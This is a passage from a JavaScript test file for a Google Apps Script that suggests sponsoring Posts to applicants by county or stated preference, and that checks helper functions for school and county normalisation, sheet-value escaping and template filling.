	assert.match(g.applyAssignments_([{ applicant_id: id(5), sponsorship_id: sid(1) }], ...index())[0].reason, /Post may still pay/);
});

test("Post suggestions use the preferred Post, or the only Post in the county", () => {
	const { g, services, apps, am } = seededSheet();
	const posts = services.ss.getSheetByName("Posts");
	g.suggestPostsByCounty();
	assert.match(services.alerts.at(-1), /Posts tab is empty/);
	const pm = g.columnMap_(posts);
	[["2", "Boise", "Ada"], ["21", "Meridian", "Ada"], ["7", "Twin Falls", "Twin Falls"]].forEach(([n, town, county], i) => {
		posts.set(i + 2, pm.post_number, n); posts.set(i + 2, pm.town, town); posts.set(i + 2, pm.county, county);
	});
	apps.set(3, am.preferred_post, "Post 21 Meridian");
	g.suggestPostsByCounty();
	assert.equal(apps.get(2, am.assigned_post), "", "Ada has two Posts and no preference: left for staff");
	assert.match(apps.getRange(2, am.assigned_post).getNote(), /Post 2 \(Boise\); Post 21 \(Meridian\)/);
	assert.equal(apps.get(3, am.assigned_post), "21");
	assert.equal(apps.get(4, am.assigned_post), "7");
	assert.match(apps.getRange(5, am.assigned_post).getNote(), /No Posts are listed for Jefferson County/);
	assert.equal(apps.getRange(7, am.assigned_post).getNote(), "", "families paying the fee don't need a Post");
});

// ---------------------------------------------------------------------------
// Small helpers
// ---------------------------------------------------------------------------

test("helper functions", () => {
	const { g } = freshScript();
	assert.equal(g.normalizeSchool_("Boise High School"), g.normalizeSchool_("boise hs"));
	assert.equal(g.normalizeSchool_("The Borah Senior High"), "borah");
	assert.notEqual(g.normalizeSchool_("Boise High"), g.normalizeSchool_("Borah High"));
	assert.equal(g.normalizeCounty_("Twin Falls County"), "twin falls");
	assert.equal(g.classifyDesignation_("Wherever it's needed most"), "Anywhere");
	assert.equal(g.classifyDesignation_("A specific high school"), "High school");
	assert.equal(g.classifyDesignation_("Boise"), null);
	assert.equal(g.escapeForSheet_("+1 208 555 0123"), "'+1 208 555 0123");
	assert.equal(g.escapeForSheet_("Hello"), "Hello");
	assert.equal(g.fillTemplate_("Hi {first_name}, {unknown}", { first_name: "Sam" }), "Hi Sam, {unknown}");
	assert.equal(g.columnLetter_(28), "AB");
	assert.equal(g.remainingCapacity_({ delegates: 3, assigned_applicants: "A-0001, A-0002" }), 1);
});

console.log(`Apps Script tests: ${passed} passed, ${failures.length} failed.`);
if (failures.length) {
	console.log(`\n${failures.map((f) => `✗ ${f}`).join("\n\n")}`);
	process.exit(1);
}
